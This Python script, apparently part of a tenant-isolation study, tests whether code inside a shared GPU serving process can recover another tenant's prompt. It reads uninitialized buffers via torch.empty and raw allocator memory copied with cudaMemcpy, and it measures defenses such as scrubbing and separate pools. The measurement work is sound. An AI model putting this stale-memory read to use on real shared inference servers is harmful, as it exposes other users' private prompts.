"""
plugin_leak.py — Task 4B exposure path: can co-resident code in the server read
another tenant's prompt as plain text?

Threat model B3 (THREAT_MODEL.md): code running inside the shared serving process
(a tool plugin, a custom op, a helper with a bug) allocates a scratch buffer with
torch.empty and reads it before writing. Nothing here uses privileged APIs.

Per trial:
  1. Tenant A's request (random secret in the prompt) runs to completion and is freed.
  2. Optional --condition empty_cache: torch.cuda.empty_cache() after A.
  3. During Tenant B's request, the "plugin" allocates int64 scratch buffers
     (sizes typical of token buffers, 16..512 tokens) with torch.empty, and
     tokenizer-decodes whatever valid token ids they contain.
  4. Success = A's secret string appears verbatim in the decoded text.

Usage: python plugin_leak.py --condition none --n-trials 30
"""

from __future__ import annotations

import argparse
import json
import sys
import time

import torch
from transformers import AutoModelForCausalLM, AutoTokenizer

from two_tenant_leak import RESULTS, chat_ids, new_secret, run_tenant_a, tenant_b_logits  # noqa: E402

TOKEN_BUF_SIZES = [16, 32, 64, 128, 256, 512]   # tokens per scratch buffer
BUFS_PER_SIZE = 8


def plugin_scratch_read(tok, vocab: int) -> str:
    """The buggy plugin: torch.empty int64 buffers, decoded without being written."""
    texts = []
    for n in TOKEN_BUF_SIZES:
        bufs = [torch.empty(n, dtype=torch.int64, device="cuda") for _ in range(BUFS_PER_SIZE)]
        for b in bufs:
            ids = [int(i) for i in b.cpu().tolist() if 0 <= i < vocab]
            if ids:
                texts.append(tok.decode(ids, skip_special_tokens=True))
        del bufs
    return "\n".join(texts)


def plugin_scratch_read_raw(tok, vocab: int) -> str:
    """A plugin that does not use torch.empty: it takes memory straight from the caching allocator
    and copies it to the host with cudaMemcpy. Same stale memory, different door."""
    import ctypes
    import numpy as np
    from tenant_isolation import _load_cudart
    cudart = _load_cudart()
    cudart.cudaMemcpy.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_int]
    cudart.cudaMemcpy.restype = ctypes.c_int
    texts = []
    for n in TOKEN_BUF_SIZES:
        ptrs = [torch.cuda.caching_allocator_alloc(n * 8) for _ in range(BUFS_PER_SIZE)]
        torch.cuda.synchronize()
        for ptr in ptrs:
            host = np.empty(n, dtype=np.int64)
            assert cudart.cudaMemcpy(host.ctypes.data_as(ctypes.c_void_p), ctypes.c_void_p(ptr), n * 8, 2) == 0
            ids = [int(i) for i in host.tolist() if 0 <= i < vocab]
            if ids:
                texts.append(tok.decode(ids, skip_special_tokens=True))
        for ptr in ptrs:
            torch.cuda.caching_allocator_delete(ptr)
    return "\n".join(texts)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--model", default="Qwen/Qwen2.5-0.5B-Instruct")
    ap.add_argument("--condition", choices=["none", "empty_cache", "control"], required=True)
    ap.add_argument("--n-trials", type=int, default=30)
    ap.add_argument("--seed", type=int, default=0)
    ap.add_argument("--isolation", action="store_true", help="alias for --defense scrub")
    ap.add_argument("--reader", choices=["torch_empty", "raw"], default="torch_empty",
                    help="how the plugin reads stale memory: torch.empty (default) or the allocator directly")
    ap.add_argument("--defense", default="none", help="none | scrub | pools | pools_noscrub (see defenses.py)")
    args = ap.parse_args()
    from defenses import make_defense
    if args.isolation:
        args.defense = "scrub"
    defense = make_defense(args.defense)
    args.isolation = args.defense != "none"

    import numpy as np
    rng = np.random.default_rng(args.seed)
    tok = AutoTokenizer.from_pretrained(args.model)
    model = AutoModelForCausalLM.from_pretrained(args.model, dtype=torch.float16).cuda().eval()
    vocab = len(tok)
    ref_b = tenant_b_logits(model, tok)

    ts = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    tag = {"none": "", "scrub": "iso_"}.get(args.defense, f"{args.defense}_")
    rtag = "raw_" if args.reader == "raw" else ""
    out_path = RESULTS / f"plugin_{tag}{rtag}{args.condition}_{ts}.jsonl"
    example_shown = False
    with open(out_path, "w", encoding="utf-8") as f:
        for trial in range(args.n_trials):
            secret = new_secret()
            if args.condition != "control":
                with defense.tenant("a"):
                    run_tenant_a(model, tok, secret, rng)
                defense.end_request("a")
            if args.condition == "empty_cache":
                defense.release("a")
            reserved = torch.cuda.memory_reserved()

            with defense.tenant("b"):                   # inside "Tenant B's request"
                text = (plugin_scratch_read_raw if args.reader == "raw" else plugin_scratch_read)(tok, vocab)
                torch.cuda.synchronize(); t0 = time.perf_counter()
                b = tenant_b_logits(model, tok)
                torch.cuda.synchronize(); b_ms = (time.perf_counter() - t0) * 1000
            defense.end_request("b")
            defense.end_trial()

            hit = secret in text
            # partial: how many of the secret's 4 groups appear anywhere
            groups = sum(g in text for g in secret.split("-"))
            ctx = ""
            if hit:
                i = text.index(secret)
                ctx = text[max(0, i - 40): i + len(secret) + 20].replace("\n", " ")
            rec = {"trial": trial, "condition": args.condition, "isolation": args.isolation,
                   "defense": args.defense, "reader": args.reader, "b_request_ms": round(b_ms, 1),
                   "reserved_bytes": reserved, "secret_recovered_verbatim": hit,
                   "secret_groups_recovered": groups, "context": ctx,
                   "decoded_chars": len(text), "tenant_b_logits_identical": bool(torch.equal(b, ref_b))}
            f.write(json.dumps(rec) + "\n")
            f.flush()
            print(f"[{args.condition} {trial + 1}/{args.n_trials}] verbatim={hit} groups={groups}/4", flush=True)
            if hit and not example_shown:
                print(f"   secret={secret}\n   plugin read: ...{ctx}...", flush=True)
                example_shown = True
    print(f"wrote {out_path}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
